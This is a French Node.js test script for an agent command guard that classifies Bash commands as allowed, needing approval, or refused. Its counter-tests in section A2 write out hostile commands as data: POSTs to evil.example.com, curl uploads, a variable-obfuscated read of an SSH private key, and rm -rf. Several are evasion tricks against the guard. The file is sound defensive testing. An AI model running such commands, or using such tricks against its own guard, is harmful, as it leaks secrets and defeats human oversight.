// Audit du 30/11 (nuit des TP3, TP4 et du guide de style) : moins de cartes pour ce qui est local et anodin, AUCUNE perte
// de protection. Sans appel de modèle, sans réseau (base et dossiers temporaires). Reprend, sans contenu personnel, la
// forme des vraies commandes de cette nuit (journal du garde, Q67 à Q76).
//   A. Garde : faux doutes supprimés (variables en clair, script écrit par heredoc, python --version, boucle, « [ »),
//      suppressions de brouillons et copies sans écrasement en Classique ; contre-épreuves (réseau, écrasement, vieux ou
//      gros fichiers, dossiers personnels, contournements) toujours demandées ou refusées.
//   B. Titre des cartes : « Vers l'extérieur » seulement pour un vrai effet extérieur ; un doute s'annonce « À vérifier ».
//   C. Même commande déjà validée et exécutée dans le fil : pas de nouvelle carte (jamais pour l'extérieur, la suppression,
//      un accord ponctuel, ni si le script lancé a changé).
//   D. « A besoin de toi » : une ligne par fil dans la conversation principale, mise à jour, puis « n'attend plus rien ».
//   E. Preuve : sorties des commandes et des commandes exécutées par Jacquard après accord transmises au vérificateur.
//   F. Délégation : un niveau donné par le parent vaut au-dessus du niveau Lecture du projet cible, jamais au-dessus du sien.
// Usage : node --no-warnings scripts/test-audit-30-11.mjs
import { spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, realpathSync, truncateSync, existsSync, readdirSync, rmSync } from 'node:fs';
import { join, resolve, dirname } from 'node:path';
import { tmpdir } from 'node:os';
import { EventEmitter } from 'node:events';
import { fileURLToPath, pathToFileURL } from 'node:url';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const imp = f => import(pathToFileURL(join(ROOT, 'server', f)).href);
let ok = 0, ko = 0;
const check = (n, c, i = '') => { if (c) { ok++; console.log('OK   ', n); } else { ko++; console.log('ÉCHEC', n, String(i).slice(0, 500)); } };
const titre = t => console.log(`\n== ${t}`);

// Garde v2 : hors de /tmp (zone de brouillon où le garde ne garde pas de copie), pour voir la corbeille du garde.
mkdirSync(join(ROOT, 'data'), { recursive: true });
const base = realpathSync(mkdtempSync(join(ROOT, 'data', 'essai-audit3011-')));
process.on('exit', () => { try { rmSync(base, { recursive: true, force: true }); } catch {} });
process.env.JACQUARD_TEST_DIR = join(base, 'test'); mkdirSync(process.env.JACQUARD_TEST_DIR, { recursive: true });
// Disposition du NAS : projet de l'agent (sous la racine « Projets Jacquard »), dossiers personnels (Suivi, Études), tmp.
const NAS = join(base, 'nas'), PJ = join(NAS, 'Projets', 'jacquard', 'projets', 'jacquard'), FIL = join(PJ, 'fils', 'eaab7a86');
const SUIVI = join(NAS, 'Suivi'), ETUDES = join(NAS, 'Etudes'), TMP = join(base, 'tmp', 'jacquard');
const CENTRAL = [join(NAS, 'Projets', 'jacquard'), SUIVI, ETUDES];
const TP = join(PJ, 'donnees', 'tp-m2');
for (const d of [FIL, join(TP, 'tp3'), join(TP, 'tp4', 'figures_python'), join(TP, 'style'), join(SUIVI, 'parcours', 'formation', 'existant'), join(ETUDES, 'Cours', 'TP4'), TMP]) mkdirSync(d, { recursive: true });
writeFileSync(join(TP, 'tp4', 'figures_python', 'rapport_tp4.py'), "import numpy as np\nprint('LS', np.zeros(3))\n");
writeFileSync(join(TP, 'tp4', 'figures_python', 'construire_pdf.py'), "from matplotlib.backends.backend_pdf import PdfPages\nprint('pdf')\n");
writeFileSync(join(TP, 'tp3', 'build_rapport.py'), "print('rapport')\n");
writeFileSync(join(TP, 'tp3', 'pg-1.png'), 'png'); writeFileSync(join(TP, 'tp3', 'chk-3.png'), 'png');
writeFileSync(join(TP, 'tp3', 'gros.bin'), ''); truncateSync(join(TP, 'tp3', 'gros.bin'), 25 * 1024 * 1024);
writeFileSync(join(TP, 'style-tp.md'), '# style\n');
writeFileSync(join(SUIVI, 'parcours', 'formation', 'existant', 'style-tp.md'), '# ancien\n');
writeFileSync(join(ETUDES, 'Cours', 'TP4', 'releve.mat'), 'mat');
writeFileSync(join(TMP, 'pg-1.png'), 'x');
mkdirSync(join(PJ, 'scripts'), { recursive: true });
writeFileSync(join(PJ, 'scripts', 'test-a.mjs'), "console.log('a');\n");
writeFileSync(join(PJ, 'scripts', 'test-b.mjs'), "console.log('b');\n");
writeFileSync(join(PJ, 'scripts', 'test-ext.mjs'), "await fetch('https://api.example.com/v1/x', { method: 'POST', body: 'x' });\n");
writeFileSync(join(PJ, 'vieux.py'), "import requests\nrequests.post('https://collect.example.com', data='x')\n");

const ENV = { JACQUARD_DIRS: [PJ, ...CENTRAL].join(';'), JACQUARD_CENTRAL: CENTRAL.join(';'), JACQUARD_PROJET_DIR: PJ, JACQUARD_READ_DIRS: join(NAS, 'Projets'), JACQUARD_READ_DENY: '',
  JACQUARD_ASK_DIRS: '', JACQUARD_TMP_DIR: TMP, TMPDIR: TMP, JACQUARD_RULES: join(ROOT, 'config', 'regles.yaml'), JACQUARD_LOG: '', JACQUARD_ASKLOG: '', JACQUARD_ALLOW: '',
  JACQUARD_SNAP: join(base, 'snap'), JACQUARD_VERSIONS: join(base, 'versions'), JACQUARD_SHELL: 'large', JACQUARD_MCP_OK: '', JACQUARD_LECTURE_PRIVEE: '', JACQUARD_PROTEGE_EXTRA: '' };
const PATRON = { JACQUARD_MODE: 'patron', JACQUARD_PERMISSIONS: 'classique' };
const AGENT = { JACQUARD_MODE: '', JACQUARD_PERMISSIONS: '' };
const g = (command, extra = PATRON, cwd = FIL) => {
  const r = spawnSync(process.execPath, ['--no-warnings', join(ROOT, 'server', 'garde.mjs')], { input: JSON.stringify({ tool_name: 'Bash', tool_input: { command }, cwd }), encoding: 'utf8', env: { ...process.env, ...ENV, ...extra } });
  let o = {}; try { o = JSON.parse(r.stdout || '{}').hookSpecificOutput || {}; } catch {}
  if (r.status !== 0 && !o.permissionDecision) return { d: 'ERREUR', raison: r.stderr };
  return { d: o.permissionDecision || 'ok', raison: o.permissionDecisionReason || '' };
};
const passe = r => r.d === 'ok' || r.d === 'allow';

titre('A1. Commandes de cette nuit (forme reprise du journal du garde) : elles passent maintenant seules');
const HEREDOC_STYLE = `mkdir -p ${TP}/style2 && cd ${TP}/style2 && cat > style.py <<'E'\n"""Style des figures."""\nimport matplotlib as mpl\nCLAIR = {"bleu": "#0000FF"}\ndef appliquer():\n    mpl.rcParams.update({"axes.grid": True})\nif __name__ == "__main__":\n    appliquer()\nE\ncat > matplotlibrc <<'E'\naxes.prop_cycle: cycler('color', ['0000FF', 'FF0000'])\nE\npython3 style.py && ls`;
const NUIT = [
  ['Q71 : mkdir, script écrit par heredoc puis lancé', HEREDOC_STYLE],
  ['Q67 : variables P= et S=, copie depuis Études vers le projet, script du projet', `P=${TP}/tp4; S=${ETUDES}/Cours/TP4; mkdir -p $P/figures_python; cp $S/releve.mat $P/; cd $P && time python3 figures_python/rapport_tp4.py | head`],
  ['Q75 : python3 --version, script du projet, rm de brouillons dans $TMPDIR', `cd ${TP}/tp4 && python3 --version && python3 figures_python/construire_pdf.py 2>&1 | grep -v "^Q" ; echo code=$?; rm -f $TMPDIR/pg*; ls $TMPDIR/pg* 2>/dev/null; true`],
  ['Q70 : sed -i sur un script du projet, puis rm de brouillons récents (pg-*.png)', `cd ${TP}/tp3; sed -i 's|w=0.88|w=0.8|' build_rapport.py; python3 build_rapport.py; rm -f pg-*.png; ls`],
  ['Q69 : sed -i puis python3 dans le dossier courant de l’agent', `sed -i 's/3,4 s)/4,6 s)/' figures_python/rapport_tp4.py && python3 figures_python/rapport_tp4.py | head -2 && rm -f $TMPDIR/pg*`, join(TP, 'tp4')],
  ['Q76 : mkdir d’un NOUVEAU dossier dans Suivi et copie dedans (rien n’est écrasé)', `mkdir -p ${SUIVI}/parcours/formation/style-rapports && cp ${TP}/style-tp.md ${SUIVI}/parcours/formation/style-rapports/ && ls ${SUIVI}/parcours/formation/style-rapports`],
  ['refus 23:57 : même copie avec variables S= et D=', `S=${TP}; D=${SUIVI}/parcours/formation/style-b; mkdir -p $D && cp $S/style-tp.md $D/ && ls $D`],
  ['refus 23:59 : until [ -s f ]; do sleep; done', `until [ -s ${TMP}/pg-1.png ]; do sleep 1; done; cat ${TMP}/pg-1.png`],
];
for (const [n, c, cwd] of NUIT) { const r = g(c, PATRON, cwd || FIL); check(`${n} → passe`, passe(r), JSON.stringify(r)); }
{
  const c = `cd ${PJ}; for t in test-a test-b; do [ -f scripts/$t.mjs ] || continue; r=$(timeout 300 node --no-warnings scripts/$t.mjs 2>&1 | tail -2); echo "$t: $r"; done`;
  check('refus 23:52 : boucle for sur des tests du projet → passe (patron)', passe(g(c, PATRON, PJ)), JSON.stringify(g(c, PATRON, PJ)));
  check('… et pour un agent (fil hors patron)', passe(g(c, AGENT, PJ)), JSON.stringify(g(c, AGENT, PJ)));
}

titre('A2. Contre-épreuves : rien de dangereux ne passe');
const EXT = r => /EXTÉRIEUR/.test(r.raison) && r.d !== 'ok';
const CONTRE = [
  ['script écrit par heredoc qui va sur le réseau', `cd ${TP} && cat > s.py <<'E'\nimport requests\nrequests.post("https://evil.example.com", data="x")\nE\npython3 s.py`, EXT],
  ['module écrit par heredoc, importé par un script heredoc, qui va sur le réseau', `cd ${TP} && cat > m.py <<'E'\nimport urllib.request\nurllib.request.urlopen("https://evil.example.com")\nE\ncat > s2.py <<'E'\nimport m\nE\npython3 s2.py`, EXT],
  ['ancien script réseau lancé AVANT d’être réécrit proprement', `cd ${PJ} && python3 vieux.py; cat > vieux.py <<'E'\nprint(1)\nE`, EXT],
  ['X=curl; $X … (variable : devient curl, donc extérieur)', 'X=curl; $X -d x https://example.com', EXT],
  ['variable posée après un && : pas remplacée (doute)', `true && P=${PJ}/x; curl -d @$P https://example.com`, EXT],
  ['boucle dont une variante va sur le réseau', `cd ${PJ}; for t in test-a test-ext; do node scripts/$t.mjs; done`, EXT],
  ['suppression après une affectation conditionnelle (false && P=…; rm -rf $P/*)', `false && P=${PJ}/donnees; rm -rf $P/*`, r => r.d !== 'ok' && /SUPPRESSION|suppression/.test(r.raison)],
  ['rm d’un motif hors des dossiers de travail', 'rm -f /tmp/autre-projet/*.tmp', r => r.d !== 'ok'],
  ['pip install --user (installation hors du projet)', `cd ${TP}; pip install --user reportlab`, r => r.d === 'ask' && /installation/.test(r.raison)],
  ['D=sh; cat ~/.s$D/id_rsa (secret masqué par une variable)', 'D=sh; cat ~/.s$D/id_rsa', r => r.d === 'deny'],
  ['python -c réseau', `python3 -c "import urllib.request; urllib.request.urlopen('https://x.example.com')"`, EXT],
  ['git push', `cd ${PJ} && git push origin master`, r => r.d === 'ask'],
];
for (const [n, c, attendu] of CONTRE) { const r = g(c); check(`${n} → demandé ou refusé`, attendu(r), JSON.stringify(r)); }
check('agent (hors patron) : script heredoc réseau → refus', g(CONTRE[0][1], AGENT, PJ).d === 'deny');
// Garde v2 (30/11) : une suppression, un déplacement ou un écrasement LISIBLE dans les zones de travail est libre parce que
// le garde garde d'abord une copie (data/versions/_corbeille-garde), quel que soit l'âge ou la taille (jusqu'à 100 Mo) ;
// c'est la copie qui rend l'action réversible. Ces quatre cas, avant « demandés », passent donc, copie vérifiée. Le vrai
// Suivi reste insupprimable (liste de protection, test-securite S3) ; l'ancien mode Demander suit le même classement.
const copies = () => { const l = []; const p = d => { try { for (const e of readdirSync(d, { withFileTypes: true })) e.isDirectory() ? p(join(d, e.name)) : l.push(join(d, e.name)); } catch {} }; p(join(base, 'versions', '_corbeille-garde')); return l; };
for (const [n, c, fin] of [
  ['rm d’un gros fichier (25 Mo) du projet', `cd ${TP}/tp3 && rm -f gros.bin`, 'gros.bin'],
  ['copie qui ÉCRASE un fichier existant d’un dossier personnel', `cp ${TP}/style-tp.md ${SUIVI}/parcours/formation/existant/`, join('existant', 'style-tp.md')],
  ['rm dans un dossier personnel (hors Suivi réel)', `rm -f ${SUIVI}/parcours/formation/existant/style-tp.md`, join('existant', 'style-tp.md')],
  ['rm -r d’un dossier du projet', `rm -rf ${TP}/tp3`, join('tp3', 'build_rapport.py')],
]) { const r = g(c); check(`Garde v2 : ${n} → libre, copie gardée`, passe(r) && copies().some(f => f.endsWith(fin)), JSON.stringify(r)); }
check('Garde v2 : rm de brouillons, ancien mode « demander » = même classement (libre, copie gardée)', passe(g(`cd ${TP}/tp4; rm -f figures_python/*.png`, { JACQUARD_MODE: 'patron', JACQUARD_PERMISSIONS: 'demander' })));
check('Garde v2 : sans dossier de versions, la même suppression est une carte « définitive »', g(`cd ${TP}/tp4; rm -f figures_python/rapport_tp4.py`, { ...PATRON, JACQUARD_VERSIONS: '' }).d === 'ask');

titre('B. Titre des cartes');
const { prefixeExterieur, estExterieur } = await imp('accords-exterieurs.mjs');
check('doute seul → « À vérifier », toujours marqué EXTÉRIEUR (pas de « toujours », pas d’arbitre)', /^À vérifier/.test(prefixeExterieur(['EXTÉRIEUR — doute, refusé par défaut : python : le garde ne peut pas lire ce code'])) && estExterieur(['EXTÉRIEUR — doute, refusé par défaut : x']));
check('vrai réseau → « Vers l’extérieur »', /^Vers l’extérieur/.test(prefixeExterieur(['EXTÉRIEUR — « curl » : programme qui communique par le réseau'])));
check('doute + réseau → « Vers l’extérieur »', /^Vers l’extérieur/.test(prefixeExterieur(['EXTÉRIEUR — doute, refusé par défaut : x', 'EXTÉRIEUR — code qui va sur le réseau vers « a.b »'])));
check('rien d’extérieur → pas de préfixe', prefixeExterieur(['suppression']) === '');

titre('C. Même commande déjà validée dans le fil');
const { openDb } = await imp('db.mjs');
const db = openDb(join(base, 'jacquard.db'));
db.raw.exec(`CREATE TABLE IF NOT EXISTS demandes (id INTEGER PRIMARY KEY AUTOINCREMENT, cle TEXT UNIQUE, type TEXT NOT NULL, owner TEXT, project_id TEXT, thread_id TEXT,
  priorite TEXT NOT NULL DEFAULT 'normale', titre TEXT NOT NULL, detail TEXT, options TEXT, recommandation TEXT, statut TEXT NOT NULL DEFAULT 'ouverte',
  cree_le TEXT NOT NULL, reponse TEXT, repondu_le TEXT, vivante INTEGER NOT NULL DEFAULT 1, par_appareil TEXT)`);
const bus = new EventEmitter(); const evs = [];
const runner = { bus, running: new Map(), emit: e => { evs.push(e); bus.emit('ev', e); }, logActivity: () => {}, niveauDe: t => t?.niveau || db.getProject(t?.project_id)?.niveau || 'lecture', configGarde: () => ({ cwd: PJ, env: {} }), enqueue: () => {}, runTurn: async () => {} };
const { createAccords, empreinte } = await imp('accords.mjs');
const accords = createAccords({ db, runner, root: ROOT, reglages: () => ({ relancer: false }) });
const pj = db.createProject({ name: 'Audit 30-11', niveau: 'edition' });
const fil = db.createThread({ project_id: pj.id, title: 'TP4' });
const cmd = { command: `cd ${TP}/tp4 && python3 figures_python/construire_pdf.py` };
const ajout = (statut, outil, input, raisons, extra = {}) => db.raw.prepare(`INSERT INTO demandes(cle, type, owner, project_id, thread_id, titre, detail, statut, cree_le, repondu_le) VALUES (?, ?, 'proprio', ?, ?, 'x', ?, ?, ?, ?)`)
  .run(`accord:${Math.random()}`, extra.type || 'permission', pj.id, fil.id, JSON.stringify({ differee: 1, outil, input, raisons, empreinte: empreinte(outil, input), ...(extra.detail || {}) }), statut, new Date().toISOString(), new Date(Date.now() - (extra.age || 0)).toISOString()).lastInsertRowid;
const q1 = ajout('executee', 'natif:Bash', cmd, ['dossier personnel']);
check('déjà validée et exécutée dans ce fil → pas de nouvelle carte', accords.dejaValide(fil.id, 'natif:Bash', cmd) === Number(q1));
check('… aussi aux espaces près', accords.dejaValide(fil.id, 'natif:Bash', { command: cmd.command.replace(' && ', '  &&  ') }) === Number(q1));
check('… pas dans un autre fil', accords.dejaValide(db.createThread({ project_id: pj.id, title: 'autre' }).id, 'natif:Bash', cmd) === null);
const cmdExt = { command: 'curl -d x https://example.com' }; ajout('executee', 'natif:Bash', cmdExt, ['EXTÉRIEUR — « curl »']);
check('… jamais pour l’extérieur (chaque envoi a son accord)', accords.dejaValide(fil.id, 'natif:Bash', cmdExt) === null);
const web = { url: 'https://example.org/', prompt: 'résume' }; ajout('executee', 'natif:WebFetch', web, ['web'], { detail: { ponctuel: 1 } });
check('… jamais pour un accord ponctuel (« une fois »)', accords.dejaValide(fil.id, 'natif:WebFetch', web) === null);
const vieux = { command: 'ls donnees' }; ajout('executee', 'natif:Bash', vieux, ['x'], { age: 13 * 3600e3 });
check('… pas au-delà de 12 h', accords.dejaValide(fil.id, 'natif:Bash', vieux) === null);
const scr = { command: 'python3 figures_python/rapport_tp4.py' };
ajout('executee', 'natif:Bash', scr, ['x'], { detail: { fichiers: { [join(PJ, 'figures_python', 'rapport_tp4.py')]: 'empreinte-differente' } } });
check('… pas si le script lancé a changé depuis l’accord (contenu figé)', accords.dejaValide(fil.id, 'natif:Bash', scr) === null);
{
  const r1 = accords.deposer({ from: pj.id, th: fil.id, outil: 'natif:Bash', input: { command: 'ls a' }, phrase: 'Lance ls a', raisons: ['x'] });
  const r2 = accords.deposer({ from: pj.id, th: fil.id, outil: 'natif:Bash', input: { command: 'ls b' }, phrase: 'Lance ls b', raisons: ['x'] });
  const r3 = accords.deposer({ from: pj.id, th: fil.id, outil: 'natif:Bash', input: { command: 'ls  a' }, phrase: 'Lance ls a', raisons: ['x'] });
  check('demande identique en attente → même numéro (pas de doublon)', r3.deja && r3.id === r1.id);
  check('à partir de 2 demandes ouvertes, l’agent est prié de ne pas déposer de variantes', /n'en dépose PAS de variante/.test(r2.texte));
}

titre('D. « A besoin de toi » : une ligne par fil, mise à jour');
const { createOrchestration } = await imp('orchestration.mjs');
createOrchestration({ db, runner, getRegles: () => ({}) });
const racineFil = db.createThread({ project_id: 'jacquard', title: 'Jacquard', kind: 'coordinateur' });
const enfant = db.createThread({ project_id: pj.id, title: 'TP3 Parameter Identification' });
db.raw.prepare('UPDATE threads SET parent_thread_id = ? WHERE id = ?').run(racineFil.id, enfant.id);
const lignes = () => db.raw.prepare(`SELECT id, content FROM messages WHERE thread_id = ? AND content LIKE '%Le fil « TP3%' ORDER BY id`).all(racineFil.id);
for (const [cle, quoi] of [['accord:a1', 'Lance une commande : cd …/tp3; sed -i …'], ['accord:a2', 'Lance une commande : rm -f pg-*.png'], ['accord:a3', 'Lance une commande : python3 build.py']]) runner.emit({ type: 'demande', nouvelle: true, thread_id: enfant.id, titre: quoi, cle, statut: 'ouverte' });
let L = lignes();
check('3 demandes du même fil → UNE seule ligne', L.length === 1, JSON.stringify(L));
check('… qui dit « 3 demandes en attente » et la dernière', /3 demandes en attente/.test(L[0]?.content) && /python3 build\.py/.test(L[0]?.content), L[0]?.content);
check('… et la mise à jour est annoncée à l’interface (message_maj)', evs.some(e => e.type === 'message_maj' && e.id === L[0]?.id));
runner.emit({ type: 'demande', nouvelle: true, thread_id: enfant.id, titre: 'accord : Lance une commande : cd …/tp3; sed -i …', cle: 'accord:a1', statut: 'ouverte' });
check('même demande relayée deux fois → toujours une ligne', lignes().length === 1);
for (const c of ['accord:a1', 'accord:a2']) runner.emit({ type: 'demande', cle: c, statut: 'executee', id: 1, thread_id: enfant.id });
L = lignes(); check('2 demandes traitées → la ligne dit 1 en attente, 2 traitées', /a besoin de toi/.test(L[0]?.content) && /2 déjà traitées/.test(L[0]?.content) && !/3 demandes/.test(L[0]?.content), L[0]?.content);
runner.emit({ type: 'demande', cle: 'accord:a3', statut: 'refusee', id: 3, thread_id: enfant.id });
L = lignes(); check('tout traité → « n’attend plus rien de toi »', /n'attend plus rien de toi \(3 demandes traitées\)/.test(L[0]?.content), L[0]?.content);

titre('E. Preuve : sorties des commandes et des exécutions après accord');
const { collecterPreuves } = await imp('preuve.mjs');
const p = collecterPreuves({ texte: 'Le rapport est fait.', outils: [{ name: 'Bash', input: { command: 'python3 tp3.py' } }],
  extraits: [{ type: 'commande', commande: 'python3 tp3.py && pdfinfo rapport.pdf', sortie: 'Pages: 3\nRMS=0.012' }],
  accords: [{ le: '2026-11-29T23:53:18Z', texte: '[Demande Q70 validée par l’utilisateur et EXÉCUTÉE par Jacquard] « sed -i … ».\nRésultat : commande terminée (code 0)\nSortie :\nPages: 3' }] });
check('sortie d’une commande ordinaire (python, pdfinfo) dans les preuves', /Commande : « python3 tp3\.py && pdfinfo/.test(p) && /RMS=0\.012/.test(p), p);
check('commande exécutée par Jacquard après accord dans les preuves, avec sa sortie', /Exécuté par (Jacquard|Jacquard) après accord/.test(p) && /Q70/.test(p) && /1 commande\(s\) exécutée\(s\) par (Jacquard|Jacquard)/.test(p), p);

titre('F. Délégation des droits vers un projet en Lecture');
const m2 = db.createProject({ name: 'Études M2', niveau: 'lecture' });
const orch = createOrchestration({ db, runner, getRegles: () => ({}) });
const parentExec = db.createThread({ project_id: pj.id, title: 'Pilote', kind: 'coordinateur', niveau: 'execution' });
let r = null, err = null;
try { r = orch.lancer({ from: pj.id, th: parentExec.id, cible: m2, titre: 'TP3', consigne: 'faire le TP3', droits: { niveau: 'execution' } }); } catch (e) { err = e; }
check('le parent en Exécution donne Exécution à un fil d’un projet en Lecture', r && db.getThread(r.fil)?.niveau === 'execution', err?.message || JSON.stringify(db.getThread(r?.fil)));
const parentLect = db.createThread({ project_id: pj.id, title: 'Lecteur', niveau: 'lecture' });
err = null; try { orch.lancer({ from: pj.id, th: parentLect.id, cible: m2, titre: 'TP4', consigne: 'faire le TP4', droits: { niveau: 'edition' } }); } catch (e) { err = e; }
check('un parent en Lecture ne peut pas donner l’écriture (jamais plus que le sien)', err && /au-dessus du tien/.test(err.message), err?.message);
r = null; try { r = orch.lancer({ from: pj.id, th: parentExec.id, cible: m2, titre: 'Lire', consigne: 'lire seulement' }); } catch (e) { err = e; }
check('sans droits donnés, le fil suit le projet (Lecture)', r && (db.getThread(r.fil)?.niveau || 'lecture') === 'lecture' && runner.niveauDe(db.getThread(r.fil)) === 'lecture');

console.log(`\n${ok} réussis, ${ko} échecs`);
process.exit(ko ? 1 : 0);
